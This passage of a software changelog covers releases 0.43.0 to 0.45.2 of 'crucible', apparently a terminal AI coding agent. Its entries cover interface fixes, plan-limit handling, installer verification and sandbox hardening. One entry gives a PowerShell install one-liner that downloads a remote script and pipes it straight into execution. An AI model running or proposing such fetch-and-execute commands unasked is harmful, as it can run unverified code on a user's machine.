  signal.** On macOS the step list was seen stuck on `detect platform`, still
  spinning two minutes later, because the installer waited without bound for a
  spinner that had not acted on the signal that ends it. A spinner still there
  a second after it is told to stop is now killed, with nothing written to the
  terminal, and the step's row is drawn as usual.
- **`/cache` keeps its indent in a narrow window.** Lines that wrapped
  started again at the left edge, out from under the reply's mark; they now
  wrap inside it, as `/context` and `/usage` do. So does the line `/model`,
  `/login` and `/logout` add when retiring the cache left resources behind or
  stopped the switch.
- **Esc closes the command list.** Between turns it used to do nothing, and
  during a turn it stopped the turn and left the list standing. It now closes
  the list in both, keeping the line, as it already closes the Ctrl+O view
  and the queue.
- **`/usage` stands in a narrow window.** With plan limits it was taller than
  a 40-column window and was printed into the transcript instead; it now
  stands as a panel and scrolls with ↑ and ↓. Every reset shows its date with
  its time, as in `resets 4 Oct 14:00`, a reset later today among them, and a
  blank row parts one plan window from the next. The notice a turn stops on
  when a plan is used up names its reset the same way.
- **Every one-line `/compact` reply answers under the line that asked.** The
  no-model warning, `nothing was sent`, `! stopped` and the note that there was
  nothing worth replacing used to stand apart, two rows down, unlike every other
  command's reply.
- **The welcome card and `/resume` agree on an empty directory.** Under
  `Recent sessions` the card said `No recent sessions` where `/resume` said
  `no earlier session for this workspace`; both now say the second.
- **`/release-notes` closed with Esc leaves the spacing other panels do.**
  It left one blank row fewer above the box, and so did a resize that closed
  it.
- **`/context` stands in a short window.** In a window shorter than its panel
  it was printed into the transcript instead, and in native mode it could
  take more than half the window; it now stands in the room it is given and
  scrolls with ↑ and ↓.
- **Wrapped text holding a control character no longer runs past the
  window's edge.** An error or a reply can carry a character a terminal would
  act on, which crucible draws as a space; wrapping counted it as nothing, so
  the row came out a column wider than the window and the terminal cut or
  wrapped it. Wrapping now counts that space, and a tab, drawn as one space,
  as one column rather than up to eight.
- **A click beside a row of the `Still running` list no longer opens it.** In
  fullscreen a click or a resting pointer on a list standing over the box
  counts on the cells the row drew, so the blank after a command on its row
  marks, opens and lights nothing.
- **A command piped in at a terminal hangs its reply's mark on the reply's
  first row.** A reply that opened with a line such as `! fly is not a mode`
  was written on the `ask ›` row and the `⎿` mark went on the line under it;
  the reply now starts on its own row under the prompt, marked, as other
  replies are. A `/release-notes` answer, a release or a refusal, starts on
  its own row too, set apart as when it is typed.
- **In native mode the box stays at the foot of the window after a turn.**
  What a turn showed under the answer pushed transcript rows into the
  terminal's scrollback, and once it ended the box was drawn directly under
  the answer, with the rows it had stood in left blank beneath it. The part of
  the window drawn again now keeps the height it grew to, so the box stays at
  the foot and the rows the turn stood in are blank between the transcript
  and the box; a panel closing leaves the box at the foot the same way.
- **`/compact` with no model answers under the line that asked.** The warning
  used to stand apart, two rows down, unlike every other command's reply.
- **The welcome card is drawn with the glyphs chosen in `/settings`.** After
  the Glyphs row was set to `ascii` in a running session, the card a
  fullscreen `/clear` or `/resume` put back, or a resize drew again, was still
  drawn in box-drawing characters; it now uses the set in force, as every row
  drawn after the change does.

## [0.45.2] - 2026-10-03

**Ctrl+B backgrounds a running command from the moment it starts again, and
`/usage` no longer hangs when `/etc/localtime` is a pipe or a device.** Both
fix behaviour 0.45.1 introduced or left open.

### Fixed

- **Ctrl+B backgrounds a command from the moment it starts.** Since 0.45.1 the
  key did nothing until the running command's row was drawn, three seconds in by
  default; the row still waits for `output.pinAfterSeconds`, but the key no
  longer does.
- **`/usage` no longer hangs when `/etc/localtime` is a pipe or a device.**
  With `TZ` unset, an `/etc/localtime` that is not a regular file of a zone
  file's size is not read, and reset times are shown in UTC, labelled as such.

## [0.45.1] - 2026-10-03

**A patch for 0.45.0: a fresh MiniMax Token Plan window no longer stops every
turn, and quick commands no longer flash a row above the working row.** On
Windows, `/resume` prints commands that run in PowerShell 5.1 and change drive,
and both installers refuse what they could not verify. Format characters that
could reorder or hide text no longer reach your terminal, and `/usage` no longer
hangs on a `TZ` that names a pipe.

### Fixed

- **A quick command no longer flashes a row above the working row.** A running
  call is drawn there, with its output and `ctrl+b to background`, only after
  three seconds, and one that finishes sooner goes straight to the transcript.
  The new `output.pinAfterSeconds` (0 to 60, also in `/settings`) sets the delay;
  `0` draws every call at once, as before.
- **The scroll rail's thumb keeps its length while a turn runs.** It used to
  shrink and grow each time a running command's output appeared and went
  under the transcript; the rail now stands beside what the turn is showing
  and counts it as the end of the transcript.
- **A checkout whose `.git` file names its git directory relatively records
  its branch again.** The path is now read from the checkout, as git reads it,
  rather than from the directory crucible was started in, so a submodule or a
  worktree made with relative paths shows its branch in `/resume`.
- **A fresh MiniMax Token Plan window no longer stops every turn until it
  resets.** A count of 0 with no share left or status to say otherwise could
  mean nothing used as much as nothing left, and was read as nothing left;
  such a window is now left unread, and only one the plan marks spent holds
  turns back.
- **The command `/resume` prints for another directory no longer expands
  anything in that directory's name on Windows.** A name holding `%`, `$` or a
  backtick is written so PowerShell reads it back exactly, and cmd runs nothing
  rather than a command built from an environment variable.
- **On Windows, `/resume` now prints a command for another directory that runs
  in PowerShell 5.1 and changes drive.** It prints a command for cmd (`pushd`),
  one for PowerShell (`Set-Location -LiteralPath`, which reads `[` and `]`
  literally) and the resume, each on its own row under its label, since `&&` is
  a parse error in the PowerShell Windows ships.
- **A checkout whose `.git` file is a symbolic link records its branch and
  lists its worktrees again.** The link is followed as git follows it, and the
  file it leads to is still read only when it is a small ordinary file.
- **`/usage` no longer hangs when `TZ` names a pipe or a device.** A `TZ`
  naming anything but a regular file of a zone file's size is not read, and
  reset times are shown in UTC, labelled as such.
- **The Windows installer matches names by their exact characters.** A
  checksum line, archive member or PATH entry whose name differs only by a
  character such as a soft hyphen is no longer taken for the one it wants.
- **`install.sh` installs exactly what it verified.** A local `--archive` is
  copied once and that copy is both hashed and unpacked, and curl no longer
  reads your `~/.curlrc`, which could change where a release is fetched from.
- **The Windows installer refuses a version followed by a newline.** Its
  version check let one through and failed later on the archive instead of
  saying the version is invalid.
- **`install.sh` accepts only an ASCII version.** Under a UTF-8 locale its
  version check took non-ASCII digits and letters, such as `é` or an
  Arabic-Indic digit; it now refuses them in every locale.
- **The rollback drill always tests the tree it runs in.** It used to reuse
  any binary left in `target/debug`, so an older build could pass in the
  tree's place; it now builds the candidate each run and refuses one whose
  version is not the workspace version.
- **Bidi overrides and zero-width spaces no longer reach your terminal.** A
  Unicode format character in a model's answer, a tool result or a file name
  could reorder or hide what was drawn around it; the screen and redirected
  output now drop them, keeping only the joiners emoji and some scripts need.

- **0.45.0's notes undersold what stops a turn.** They said only a used-up
  ChatGPT plan, or one model's own limit, stops turns; a spent plan-wide window
  of a Kimi Code or MiniMax Token Plan sign-in stops turns on every model too.

## [0.45.0] - 2026-10-03

**`/context`, `/usage` and `/settings` show where the window, the session and
your plan stand, and `output.screen: native` keeps the session in your
terminal's own scrollback.** Colour follows one written rule, with
`output.transcriptColours` choosing how much a reply spends, and the default
tone sends about a quarter fewer bytes of instructions. Windows has an
installer, `install.ps1`, and `CRUCIBLE_CODE_MOUSE_SCROLL_SPEED` now refuses
`1` and `2`.

### Added

- **`/context` shows how the model's window is spent.** One bar across the
  window and a row each for the system prompt, project instructions, tool
  schemas, MCP tool schemas, messages, the reserve and what is free, with
  tokens and share; free reads the same as `window left` on the prompt line.
  It opens mid-turn too, showing what the turn last reported.
- **`/usage` shows what the session has used and how much of your plan is
  gone.** Cost (`not priced` where the model has no price, never `$0.00`, and
  `at least` once an answer is stopped before its cost is reported), request and
  wall time, lines changed, tokens and the context bar, then a bar for every
  limit a ChatGPT sign-in has, plan-wide and for each model it limits on its
  own, the 5-hour, weekly and monthly limits of a Kimi Code sign-in or key, and
  the 5-hour and weekly limits of a MiniMax Token Plan key, each with its reset
  in local time. Opening it, or the Usage tab of `/settings`, asks the vendor
  for those limits at most once a minute and only once you have agreed to what
  is sent there; any other key says `limits not reported`, and a model's spent
  limit stops turns on that model alone.
- **`/settings` changes a setting without editing JSON.** Its Config tab lists
  each switch and short choice, plus the mouse scroll speed, with a `/` search;
  a change is written to your user file. The themes, glyphs, tool detail,
  scroll rail and speed and the send key change at once, and a row only a new
  start reads, such as colour, says `applies at next start`. Status shows the
  version, model, sign-in, paths, session, sandbox and permission mode, read
  only, and Usage is the `/usage` panel.
- **`/release-notes` opens a list of releases to choose from.** It shows the
  eight newest with their dates and entry counts, a row that reveals the rest,
  and Enter prints the chosen release alone. `/release-notes <version>` is
  unchanged, and `/release-notes all` prints every release at once as the bare
  form did.
- **`output.screen: native` keeps the session in your terminal's own
  buffer.** Finished lines are written once into the terminal's scrollback and
  only the part still changing at the foot is redrawn, so scrolling, search,
  selection and copy are your terminal's. It is read at start, `/settings` has
  a Screen mode row, and the scroll rail and crucible's own selection are off
  there.
- **The model can mark the answer it recommends.** In a question put by
  `ask_user`, one answer may be marked recommended and listed first, and it is
  drawn with `(Recommended)` after its name. What you choose and what is sent
  back is still the name alone.
- **`/resume` reaches every indexed session and can show other projects,
  branches and worktrees.** It lists up to 100 of this directory's sessions
  where it used to stop at those among the 64 newest logs, and opens even where
  only another directory has any. <kbd>Ctrl+A</kbd> shows every project,
  <kbd>Ctrl+B</kbd> keeps this branch and <kbd>Ctrl+W</kbd> adds this
  repository's other worktrees, each named on the keys row by what it does next.
  Enter on another directory's session says the `cd … && crucible --resume <id>`
  that picks it up there, on two rows where one is too narrow to hold it.
- **Windows has an installer.** In PowerShell 5.1 or 7,
  `irm https://github.com/augments-labs/crucible-code/releases/latest/download/install.ps1 | iex`
  verifies the Windows archive against `SHA256SUMS` before unpacking it into
  `%LOCALAPPDATA%\Programs\crucible\bin`, and says how to put that directory
  on `PATH`, which it changes only under `-AddToPath`.
- **A used-up ChatGPT plan stops the turn instead of failing it.** A window
  already at 100% with its reset ahead ends the next turn before anything is
  sent, and the vendor's own usage-limit refusal is no longer asked again;
  either way a notice names the window and when it resets, in local time,
  and lines queued behind the turn wait over the prompt (ctrl+q) until you
  send one. Clients with no terminal get the `plan_limit` code at protocol
  revision 2.

### Changed

- **Colour follows one written rule, and you choose how much a reply spends.**
  Each line has at most one accented thing for the eye to land on, not
  counting the edges of a frame around it, such as the one around a question;
  colour that means something keeps that meaning in every theme, and nothing
  is said by colour alone, so the colourblind themes and `color` set to
  `never` lose nothing. `output.transcriptColours`, a `/settings` row that
  applies at once, is `calm` by default (inline code and paths in the theme's
  colour, links in a second colour, headings, bold and tool names bold in your
  own foreground), and `balanced` and `rich` add colours for paths, versions,
  a call's argument, headings, lists, quotes and figures. The rule and the
  three are in the theme section of the configuration docs.
- **The installers show each step as it runs.** In a terminal, `install.sh`
  and `install.ps1` mark each of detect platform, download, verify checksum,
  unpack and install, draw a bar while the archive downloads, and end with
  where crucible went and how to put it on `PATH`. Piped, or under
  `NO_COLOR` or `TERM=dumb`, they print one plain `install:` line per step, and
  a failure during one of those steps names it; flags, downloads, destinations
  and exit codes are unchanged.
- **The queue box always says how to open the queue, and the queue can delete a
  message.** `ctrl+q edit` is on the box's bottom edge for one waiting message
  as for many, and the open queue ends in a footer naming <kbd>↑</kbd><kbd>↓</kbd>,
  <kbd>e</kbd> to edit, <kbd>d</kbd> to delete and <kbd>Esc</kbd>. Messages wrap
  there instead of being cut; <kbd>x</kbd> still edits.
- **A scroll rail on the transcript's right edge replaces the map behind the
  bottom-row label.** Its thumb shows which part of the transcript is on screen
  and a mark stands at each prompt; a click scrolls there, a drag on it scrolls
  with the pointer, and a click on a mark lands on that prompt. The prompt you
  are reading under has a larger mark, shown on the thumb too, and a pointer on
  the rail lights the track and marks and enlarges the mark under it. It is on
  by default and the transcript wraps one column narrower for it, so set
  `output.scrollRail` to `false` to keep the full width.
- **`CRUCIBLE_CODE_MOUSE_SCROLL_SPEED` now takes 3 to 30, and its schema says so
  with bounds.** `1` and `2`, a leading `+` and a leading zero are refused with
  the range named; in a configuration file the value may now be a JSON integer
  as well as a string. Set a value of 3 or more to keep the setting.
- **A turn in the default tone spends about a quarter fewer bytes on
  crucible's own instructions.** The system prompt and the descriptions of the
  tools sent with every request are shorter, as are the compaction request and
  the tools found by search, with no instruction dropped and no tool, argument
  or choice renamed.
- **The command list opens in a short window, scrolling with a count.** Where
  there is no room for every command, as at 24 rows while a turn runs, it shows
  what fits and ends on a quiet `↓ 2 more` row, with `↑ N more` over it once
  <kbd>↓</kbd> has walked it down. It used to stay closed there.

### Fixed

- **Editing a queued message no longer loses it when the box cannot take it.**
  With text already in the box, <kbd>e</kbd> or <kbd>x</kbd> on a queued message
  too long to fit beside it took the message out of the queue and put it
  nowhere. It now stays queued and marked, and the box keeps what you typed.

## [0.44.2] - 2026-10-01

**Every model crucible knows now starts at its native context window, and a
request too long for an Anthropic, Meta or MiniMax model makes room instead of
ending the turn.** Most models now compact near a million tokens rather than
200,000, so a long session costs more per turn; set `defaultContextWindow` or
`contextWindow` to compact sooner. A front end with no terminal no longer
records a prompt or `/compact` that no model can answer.

### Changed

- **Every model crucible knows now uses its native context window by
  default.** Most offered models now manage against about a million tokens
  instead of 200,000, so a session may grow to that size before it is
  compacted, and each turn costs more as it grows; Gemini, xAI and OpenAI with
  a key also charge more per token once a request passes a threshold. OpenAI's
  models are held to 872,000, the most its ChatGPT sign-in takes. Set
  `defaultContextWindow` or `contextWindow` under `providers.<name>` to compact
  sooner.

### Fixed

- **A prompt or `/compact` with no model to ask records nothing, whatever
  sends it.** A front end with no terminal could take a turn on a session with
  no model chosen, or with nothing set up to serve the model named, and the
  prompt was written into the session before it was refused. Both are now
  answered with what is missing (a credential, a provider or a model) and
  nothing is recorded or sent; at a terminal, `/compact` gives the warning a
  prompt does and ends a piped run as one does, and "Carry on from summary" on
  a resumed session gives that warning too.
- **An Anthropic or Meta request too long for the model makes room and asks
  again.** Neither sends a code for that refusal, so it ended the turn; crucible
  now reads each by its shape and opening words and compacts mid-turn instead,
  and does the same for MiniMax where its refusal has the wording matched.
  MiniMax's wording is not confirmed against its own pages, so a refusal
  worded otherwise still ends the turn. On Google, DeepSeek, Moonshot, Qwen,
  xAI and MiMo a request too long for the model still ends the turn, and a
  lower `defaultContextWindow` avoids it.

## [0.44.1] - 2026-10-01

**Web search follows `/model`, and a prompt nothing can answer is no longer
recorded.** Searches and fetches now go to the model, provider and credential
in force after `/model`, `/login` or `/logout`, holding a contributor model's
queries until its yes. A Z.ai request too long for the model makes room and
asks again, MiniMax's plan rows are named apart from its key rows, and a
background command that ended after a refused stop no longer reads as refused.

### Changed

- **A MiniMax plan key is named apart from a MiniMax API key.** The
  subscription rows of `/login` read `MiniMax Token Plan · minimax.io` and
  `MiniMax Token Plan · minimaxi.com`, so `/model`'s heading and what `/login`
  says a key replaces tell a plan key from a pay-as-you-go one. A key already
  stored stays where it is.

### Fixed

- **A background command that ended after a refused stop no longer reads as
  refused.** When a stop could not be confirmed in time, as on a busy Mac,
  the command kept its refused mark after crucible had found it ended. Only a
  command that is still running is marked refused now.
- **At a terminal, a prompt for a model nothing serves is no longer recorded.**
  `crucible --model foo` with no provider set up took a turn for typed and
  queued prompts and wrote them into the session before refusing them. Each now
  gets the warning a session with no model gives and takes no turn, and a line
  queued with no model does the same.
- **A Z.ai request too long for the model makes room and asks again.** Z.ai's
  "Prompt too long" refusal now compacts the session mid-turn and the turn
  carries on, where it used to end the turn. Meta's refusal of an over-long
  request carries no code and MiniMax's `1039` "Token limit exceeded" cannot be
  told apart from a rate limit, so both still end the turn.
- **Web search follows `/model`.** A search named the model the run started on
  after the session moved to another, so a run started on a Meta contributor
  model kept searching on it, and a run that declined one held every search.
  A search now names the model asked now, from the provider asked now, and is
  held only while that model's route waits for its yes. After a switch to a
  provider with no web search, or no usable credential for one, a web call
  answers that nothing was sent, where before it went to the provider the run
  started on.

## [0.44.0] - 2026-10-01

**Seven more vendors, the newest OpenAI and Anthropic models, and `/fast` for
a vendor's faster tier.** Meta, xAI, DeepSeek, Z.ai, Qwen, MiMo and MiniMax
join as rows of `/login`, `/model` lists what your credential serves, and
crucible asks once before sending anything to a vendor that may train on it.
The Windows sandbox helper no longer sees your provider keys, and `--continue`
resumes your latest session whichever build wrote it. Before rolling back to
0.43.3, set `provider` to one it serves and delete `"fast": true` and the
`contentUse` block from your configuration file.

### Added

- **Crucible asks once before sending to a vendor that may train on it.** A
  ChatGPT plan, Kimi Code, the Kimi open platform, a Gemini key on unpaid
  quota, MiniMax, a Qwen plan on aliyun.com, a Z.ai key of bigmodel.cn and
  Meta's two contributor models stand what the vendor says before the first
  message, sign-in or renewal goes, and nothing leaves until you choose Use it anyway, which is kept
  under `contentUse.accepted` in your own configuration file. Before rolling
  back to 0.43.3, delete the `contentUse` block from that file, or 0.43.3 stops
  on it.
- **Kimi Code signs in on kimi.ai as well as kimi.com.** `/login` has a row for
  each Kimi site, for a sign-in and for a Kimi Code Console key, and each
  credential goes only to its own site's hosts. Rolling back to 0.43.3 keeps
  every credential, though 0.43.3 does not use a kimi.ai one; a Kimi sign-in or
  Moonshot key stored there is the one 0.44 keeps at its next start, and it says
  which kimi.ai credential it removed.
- **`/fast` asks a model for its vendor's fast form, at its price.** OpenAI,
  Anthropic and Google models that have one show the vendor's price and caveat
  before you choose, and the label adds `fast` only after an answer served fast;
  where crucible recognises a refusal of fast, the request is sent once more at
  standard speed. Before rolling back to 0.43.3, delete `"fast": true` from each
  provider in your configuration file, or 0.43.3 stops on it.
- **Seven more vendors: Meta, xAI, DeepSeek, Z.ai, Qwen, MiMo and MiniMax.**
  Each is a row of `/login`, with a row per site or plan where the vendor has
  several, and its models in `/model`; their keys are read from
  `META_API_KEY`, `XAI_API_KEY`, `DEEPSEEK_API_KEY`, `ZAI_API_KEY`,
  `DASHSCOPE_API_KEY`, `MIMO_API_KEY` and `MINIMAX_API_KEY`. Before rolling
  back to 0.43.3, set `provider` in your configuration file to one 0.43.3
  serves (`anthropic`, `google`, `moonshot` or `openai`), or 0.43.3 stops on it.
- **GPT-6.1 Sol, GPT-6 Sol, GPT-6 Luna, Claude Opus 5.5 and Claude Sonnet 5.5
  are offered.** `/model` lists what the credential in use serves, headed by
  it, so a ChatGPT sign-in no longer offers `gpt-5.5`, and a row under the list
  says what an API key would add.
- **`/release-notes` prints what changed in each release.** Older releases get
  a row each with how many entries they added, changed and fixed, the ten
  newest are printed in full, and the one you are running is marked `this
  version`; `/release-notes 0.41.1` prints one alone. The notes are the
  changelog the binary was built from, so they need no network.

### Changed

- **`/login` refuses a key meant for another row.** A key whose prefix
  belongs to another of the vendor's rows, such as a MiniMax Token Plan key on
  its pay-as-you-go row, is refused in the key box before it is stored or sent,
  and the box stays open for the right one.
- **`/login` opens on two ways to pay.** It asks whether usage comes from your
  account's plan or your own API key, lists the rows of each with `signed in`
  on the one you hold, and says what a choice replaces before it replaces
  anything. Words after `/login` narrow the rows, and Escape goes back one
  screen at a time.
- **The model is named one way wherever it is drawn.** The row under the box,
  the `/model` panel's title and the row answering `/model` now all read
  `openai · gpt-5.6-sol · high`, and the answer names the rung it will be asked
  on. What you type after `/model` and `--model` keeps `provider/model`.
- **A line that opens with a path is sent as a prompt, and a mistyped command
  names the nearest ones.** `/tmp is full` and `/modle gpt-6-sol` used to be
  refused as unknown commands; a line whose first word names no command and
  has more after it is now a prompt. A word typed alone that names no command
  is still refused, in two rows naming the nearest commands instead of the
  whole list, and a command's name turns to the accent colour once typed.

### Fixed

- **The Windows sandbox helper no longer sees your provider keys.**
  `crucible-sandbox-broker.exe` was started with every variable of crucible's
  own environment, provider API keys included. It now starts from a cleared
  environment holding only `SystemRoot`; the confined command still gets
  exactly the map it got before.

- **The open platform address for a Kimi key is given whole.** The help text
  and the docs said to set `providers.moonshot.baseUrl` to
  `https://api.moonshot.ai/v1`, but crucible posts to that address as written,
  so the request missed the endpoint; the address to set is
  `https://api.moonshot.ai/v1/chat/completions`.

- **A Kimi sign-in that does not complete leaves the credential store as it
  was.** It wrote an installation identity before its first request, so a
  sign-in that was refused, denied or left still changed the file.
- **A row that offers to expand opens once its result is no longer in memory.**
  Past the half mebibyte of results held in memory, older rows still offered
  `ctrl+o to expand` and opened nothing, after a resume or late in a long
  session. <kbd>Ctrl+O</kbd> and a click now read such a result back from the
  session log when the view reaches it, and a row that can no longer open
  anything stops offering.
- **A click on a changed file's result opens it.** The result was held against
  a line above the row that offered it, so the row named the key and a click on
  it opened nothing.
- **A mistyped command typed while a turn runs is said back as you typed it.**
  The panel it stood was headed `/exit`, the command an unknown word was taken
  for, over `names no command`.
- **Enter on a lone `/` while a turn runs leaves it in the box.** It was queued
  and sent to the model as a prompt once the turn ended.
- **A redirected run asking for a model nothing serves now fails.** `crucible
  --model foo` with no provider set up ended 0 after recording every piped
  prompt; it now says there is no model to ask and exits non-zero, as a run
  with no model does.
- **`--continue`, the welcome list and `/resume` follow start time across old
  and new session names.** Sessions named by builds before 0.25 sorted after
  every newer one, so `--continue` picked up the newest old session and the
  lists showed old sessions first or left newer ones out. An index an earlier
  build kept is repaired once, and rolling back to 0.43.3 stays safe.
- **The configuration schema and `--help` say what the build does.** Editors
  now offer the `compaction.keep`, `recap` and `askOnResume` defaults, mark a
  `promptCaching.namespace` or `maxSeconds` that a start refuses, and say which
  keys only your home file may set, and `--help` names `CRUCIBLE_CODE_HOME`
  beside `~/.crucible`.

### Internal

- **Chat Completions is one module that names no vendor.** Kimi is its first
  dialect, supplying its addresses, its headers, how it counts a response and
  how it spells effort, so a second vendor on that wire adds a dialect rather
  than a copy. Nothing Kimi is sent or reads changed: its requests, responses
  and allocations are held to what the code produced before the move.

## [0.43.3] - 2026-09-29

**The browser `/login` opens no longer carries your provider keys, and a mode
or model you choose while a turn runs takes effect when that turn ends.** A
sandboxed command is told `502 Bad Gateway` rather than `403 Forbidden` when an
allowed host is down or cannot be looked up, and a proxy that refuses its
password is sent it once per connection. A prompt cache kept for a session,
workspace or user now outlasts the run that made it, and output redirected
under `output.color` set to `always` keeps the model's markdown.

### Fixed

- **Output redirected to a file or pipe under `output.color` set to `always`
  keeps the model's markdown markers.** That setting dropped them from a
  redirected run, so `**loud**` came out as `loud`, and the file got no colour
  either. The markers now stay exactly as the model wrote them, and the
  documentation no longer promises colour into a file.
- **A mode you step to or a model you pick while a turn runs now shows between
  turns.** Both waited for the next turn's start, so the row went back to the
  old mode and model once the turn ended, and a <kbd>Shift-Tab</kbd> made there
  was overruled by the held step when you sent your next line. A turn could run
  in `fullAccess` while the row said `allowEdits`, and its commands were not
  asked about.
- **A sandboxed command is no longer told `403 Forbidden` for an allowed host
  it cannot reach.** A name this machine could not look up, and a host reached
  straight that refused or timed out at every permitted address, both got the
  answer for a denial. They now get `502 Bad Gateway`, with a line saying the
  host could not be resolved or that no address it is allowed at answered.
- **A prompt with no provider chosen no longer tells you to set a key you
  already have.** With keys for more than one provider and none chosen, the
  welcome said to pick a provider, but a prompt afterwards, `/effort` and a
  piped run said to use `/login` or set an API key. They now say what the
  welcome says, and follow a `/logout` made during the session.
- **A line queued during a long tool call no longer ends a full turn with no
  room.** When the window filled and nothing older was left to recap, a line
  you typed while the call ran kept the last-resort recap from seeing the
  finished call, and the turn stopped with "there is no room left in the
  model's window". The recap now covers everything before the line and keeps
  the line word for word.
- **`--with-mcp` against a configuration with no servers now reads as a
  sentence.** It said "this configuration has no servers are written down under
  mcp.servers"; it now says "this configuration has none under mcp.servers".
- **A proxy that answers `407` to its password is sent it once per connection,
  not once per address.** A sandboxed command reaching a host with several
  addresses sent the refused credential for each of them, up to sixteen times,
  which can lock the account on a proxy that counts failed sign-ins. The first
  `407` now ends the attempt.
- **A prompt cache kept for a session, workspace or user now outlasts the run
  that made it.** Each start gave that session, workspace or user a cache scope
  of its own, so OpenAI and Kimi were sent a new routing key and a persistent
  cache made by one run was never found by the next. The scope now follows the
  tools a request offers rather than the run that listed them, as
  `isolationScope` describes.
- **The browser `/login` opens no longer inherits your provider keys.** It was
  started with crucible's whole environment, so a browser opened by it carried
  `ANTHROPIC_API_KEY` and the other key variables for as long as it ran. Each
  provider's usual variable and any `apiKeyEnv` names are now left out; the
  rest of the environment stays so the browser can still open.
- **A prompt refused by a full queue no longer reaches the running turn.**
  Past 64 waiting prompts or 1 MiB, the prompt stayed in the box as documented,
  but the turn was handed it anyway, once more for every press of Enter. It now
  goes to the turn only once the queue has taken it.
- **On Windows, a renewed subscription sign-in is no longer lost while another
  crucible is reading `auth.json`.** Writing the rotated tokens failed with
  "Access is denied" whenever a second crucible had the file open at that
  moment, and the spent ones stayed on disk. That reader now keeps the copy it
  opened while the new file takes its name, as on Linux and macOS.
- **A line written under Something else now reaches the agent on a question
  that takes several answers.** The line showed on its own row, but the answers
  read back and sent left it out, so the agent never saw it. It now comes back
  after the answers you chose.

## [0.43.2] - 2026-09-29

**A confined command can now reach its allowed hosts through your `http://`
proxy.** Behind a proxy that is the only way out, those hosts used to be
unreachable from inside the sandbox. A session picked up with the same tools no
longer tells the model its tools changed. The documentation now explains how a
turn runs, with a diagram of the loop.

### Fixed

- **A session picked up with the same tools no longer tells the model its tools
  changed.** Every `--continue` and `--resume` used to send a note naming a new
  toolset generation, even when no tool had been added or removed. The model is
  now told about its tools again only when their names differ from what it last
  heard.
- **A confined command's allowed connections now go through your `http://`
  proxy.** The per-command proxy connected straight to each allowed host, so
  behind a proxy that is the only way out, allowed hosts were unreachable from
  inside the sandbox. It now follows `HTTPS_PROXY`, `HTTP_PROXY`, `ALL_PROXY`
  and `NO_PROXY` as crucible's own requests do: it goes past a SOCKS proxy they
  go past, and under an `https://` proxy or one they refuse it fails those
  connections with `502` instead of going around it.

## [0.43.1] - 2026-09-28

**A session picked up after crucible died mid-turn now tells the model what its
finished tool calls did.** The pick-up used to drop the whole pass, which left
the model free to run a finished command or edit again. The release page is now
a short summary with a link to every change. The documentation now says how to
turn confinement on for each platform, how compaction runs, what the model is
told with each request and what crucible connects to.

### Changed

- **A release page is now the release's summary and a link to every change.**
  It used to repeat the version's whole changelog section, which for 0.43.0 ran
  to 471 lines. The full list stays in `CHANGELOG.md`, linked from the page.

### Fixed

- **A session picked up after crucible died mid-turn keeps the tool calls that
  had already finished.** The pick-up used to drop the whole pass, so the model
  could run a finished command or edit a second time; it now gets each finished
  call's recorded result. A call in that pass that had not finished is answered
  as interrupted, and a pass where no call finished is still dropped.
- **The rollback drill checks 0.43.0, the release you would now roll back
  to.** It still ran 0.42.0 after 0.43.0 was published, so nothing proved
  0.43.0 reads what the next release writes. `RELEASING.md` now moves it to
  each release as soon as that release is published.

## [0.43.0] - 2026-09-28

**Turns, tool calls, logins and the pipes of hosted servers now run as tasks
on one runtime the application owns.** Esc therefore stops a web search or
fetch, a login, or a turn waiting on a token renewal at once, and the renewal
itself still finishes and is saved. `crucible config check` is new: it checks
the effective configuration without starting anything. There is no managed
installer or self-update in this release: install and upgrade with the same
`install.sh` as 0.42.0.

### Removed

- **`crucible-core` is gone.** It had become a crate of re-exports, and every
  name it carried is now imported from the crate that owns or hands it out,
  which the workspace map in `AGENTS.md` lists. Nothing a person runs changes.
- **The old blocking HTTP client is gone.** Every outgoing request now goes
  through `crucible-http`, so a turn, a web search or fetch and the release
  check share one TLS configuration and one hostname-lookup owner. Turns and
  web share a single connection pool; the release check keeps its own pool so a
  background check cannot hold a connection the run is using, and it makes its
  trust and proxy decisions from the same configuration rather than its own.
  The `Https` type and its `Response` return are removed with it, along with the
  third-party crate and its pin.

### Added

- **An HTTP client for outgoing requests to share, as its own crate.**
  `crucible-http` is an asynchronous HTTP/1.1 client with rustls over the
  compiled-in roots, `http://` and `https://` proxies chosen from the
  environment as before and reached through `CONNECT`, redirects handed back
  rather than followed, bounded hostname lookups with an optional 5 s
  deadline, a minute each for sending a request's body and awaiting the
  response head, and a bounded response head.
  A proxy's credential is registered for redaction on the headers a request is
  sent with, so `Http::send` takes them mutably. Provider turns, web posts,
  account requests and release discovery all use it, over one pool for turns
  and web.
- **Release discovery is owned work with a cached startup answer.**
  `crucible-update` reads the existing `release` cache without opening a socket
  and moves the post-frame discovery request onto the application's runtime. It
  keeps the same GitHub answer, 24-hour freshness rule, 10-second lifetime,
  256 KiB body ceiling and atomic cache replacement, while a separate pool and
  a bounded shutdown keep the check from outliving the run.
- **One runtime the application owns.** `crucible-app` lends a multi-thread
  runtime of 4 workers and at most 18 blocking threads, with a timer and an
  I/O driver, through `services::Services`. It is built only when first asked
  for and shut down within 2 s once a run ends.
- **A sandboxed command's pipes can be read and written asynchronously.**
  `SandboxOutput` gains a waiting `read`, and `SandboxProcess` gains
  `take_async_stdin`, which hands back a `SandboxInput`; both have defaults
  built on the synchronous methods, so a backend written before them compiles
  unchanged. The local backend waits on a pipe through the caller's Tokio
  runtime on Unix and through a thread each pipe owns on Windows. Nothing uses
  them yet, so nothing a user runs behaves differently.
- **A hosted program's frames can be read and sent asynchronously, and its
  finish awaited.** In `crucible-transport`, `Frames::next_frame_async` and
  `Written::send_async` work over Tokio's readers and writers with the same
  1 MiB ceiling and the same refusals as the blocking pair, and
  `Finish::after_async` waits up to 10 s for a stop that yields to the runtime
  before reporting it as unconfirmed cleanup, while a stop that does its work in
  its first poll runs to completion. Nothing uses them yet, so nothing a user
  runs behaves differently.
- **Response bodies read within bounds, and a cancelled request closed.**
  `crucible-http` reads a body as it arrives with a tick every 250 ms of
  quiet, whole within a caller's limit and deadline, or as a refusal's first
  8 KiB within 10 s, each reading one byte past its limit so a cut body is
  reported as cut; dropping a request or a body's reader closes its
  connection, and a client makes at most four connections at once. Provider
  turns, web posts and release discovery use these readers.
- **A bounded worker for a tool's blocking work.** `ToolWorker` runs at most 4
  jobs at once on the application runtime's blocking threads, and a call
  cancelled while it waits for room leaves without starting its job, while one
  cancelled or dropped once its job runs asks the job to stop through a child
  of its `Cancel` and gives the place back only when the job returns.
  `ToolContext::with_worker` lends a call one and `Services::tool_worker`
  builds the run's worker when first asked for.
